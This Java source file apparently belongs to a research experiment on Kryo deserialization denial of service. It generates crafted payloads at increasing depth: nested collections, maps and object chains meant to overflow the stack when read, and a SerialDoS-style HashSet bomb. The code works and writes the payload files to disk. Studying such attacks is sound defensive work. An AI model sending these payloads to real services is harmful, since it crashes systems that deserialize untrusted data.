package io.github.ssc_fort.experiments.kryo;

import com.esotericsoftware.kryo.Kryo;
import com.esotericsoftware.kryo.io.Output;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Set;

/**
 * Depth-parameterised object-graph generators {@code g(n)} for the Kryo experiment. Each builds a
 * malicious graph <b>iteratively</b> (so construction never recurses) and serializes it with Kryo.
 *
 * <p>The recursive-topology graphs (nested collection / map / object chain) are serialized on a
 * writer thread with a very large stack, so the <b>write</b> succeeds and the blow-up is on the
 * <b>read</b> side — the realistic vector, where an attacker supplies the bytes. The hash-set bomb
 * reuses the paper's SerialDoS many-to-many {@link HashSet} graph: writing is cheap, but Kryo's
 * reconstruction re-inserts fully-populated child sets, driving the recursive {@code HashSet.hashCode()}.
 */
public final class KryoGenerators {

    private KryoGenerators() {}

    /** Nesting levels per escalation step for the linear-recursion topologies. */
    public static final int NEST_STEP = 500;

    static Kryo newKryo() {
        Kryo kryo = new Kryo();
        kryo.setRegistrationRequired(false);   // write class names; no pre-registration needed
        kryo.setReferences(true);              // preserve shared/cyclic structure (the DAG)
        return kryo;
    }

    /** Serialize on a writer thread with a 1 GB stack, so a deep WRITE does not overflow. */
    static byte[] serializeDeep(Object graph) {
        final byte[][] out = new byte[1][];
        final Throwable[] err = new Throwable[1];
        Thread t = new Thread(null, () -> {
            try {
                Kryo kryo = newKryo();
                try (Output o = new Output(1 << 16, -1)) {   // -1 = grow unbounded
                    kryo.writeClassAndObject(o, graph);
                    o.flush();
                    out[0] = o.toBytes();
                }
            } catch (Throwable e) { err[0] = e; }
        }, "kryo-writer", 1L << 30);
        t.start();
        try { t.join(); } catch (InterruptedException e) { Thread.currentThread().interrupt(); }
        if (err[0] instanceof RuntimeException) throw (RuntimeException) err[0];
        if (err[0] != null) throw new RuntimeException(err[0]);
        return out[0];
    }

    // ---- 01: nested ArrayList [[[ ... ]]] -> CollectionSerializer.read recursion -> SOF ----
    public static byte[] nestedCollection(int depth) {
        int n = Math.max(1, depth) * NEST_STEP;
        Object cur = "leaf";
        for (int i = 0; i < n; i++) { ArrayList<Object> outer = new ArrayList<>(1); outer.add(cur); cur = outer; }
        return serializeDeep(cur);
    }

    // ---- 02: nested HashMap {k:{k:{ ... }}} -> MapSerializer.read recursion -> SOF ----
    public static byte[] nestedMap(int depth) {
        int n = Math.max(1, depth) * NEST_STEP;
        Object cur = "leaf";
        for (int i = 0; i < n; i++) { HashMap<String, Object> m = new HashMap<>(); m.put("k", cur); cur = m; }
        return serializeDeep(cur);
    }

    // ---- 03: self-referential Node{next} chain -> FieldSerializer.read recursion -> SOF ----
    public static byte[] objectChain(int depth) {
        int n = Math.max(1, depth) * NEST_STEP;
        Node head = null;
        for (int i = 0; i < n; i++) { Node x = new Node(); x.next = head; head = x; }
        return serializeDeep(head);
    }

    // ---- 04: SerialDoS many-to-many HashSet bomb -> recursive HashSet.hashCode() on read ----
    public static byte[] hashSetBomb(int depth) {
        return serializeDeep(buildBomb(Math.max(1, depth)));
    }

    // ---- control: flat ArrayList of n integers (linear) ----
    public static byte[] flat(int n) {
        int m = Math.max(1, n);
        ArrayList<Integer> list = new ArrayList<>(m);
        for (int i = 0; i < m; i++) list.add(i);
        return serializeDeep(list);
    }

    /** The paper's SerialDoS bomb (Listing 1.1): every child referenced by two parents. */
    static Set<Object> buildBomb(int depth) {
        Set<Object> root = new HashSet<>();
        Set<Object> s1 = root, s2 = new HashSet<>();
        for (int i = 0; i < depth; i++) {
            Set<Object> c1 = new HashSet<>(), c2 = new HashSet<>();
            c1.add("foo");
            s1.add(c1); s1.add(c2); s2.add(c1); s2.add(c2);
            s1 = c1; s2 = c2;
        }
        return root;
    }

    /** Self-referential composite type (the paper's Topology): a node holding a node. */
    public static final class Node { public Object next; public Node() {} }

    public static void main(String[] args) throws Exception {
        String dir = args.length > 0 ? args[0] : ".";
        int n = args.length > 1 ? Integer.parseInt(args[1]) : 6;
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-collection-" + n + ".kryo"), nestedCollection(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-map-" + n + ".kryo"), nestedMap(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "object-chain-" + n + ".kryo"), objectChain(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "hashset-bomb-" + n + ".kryo"), hashSetBomb(n));
        System.out.println("wrote 4 samples at depth " + n);
    }
}
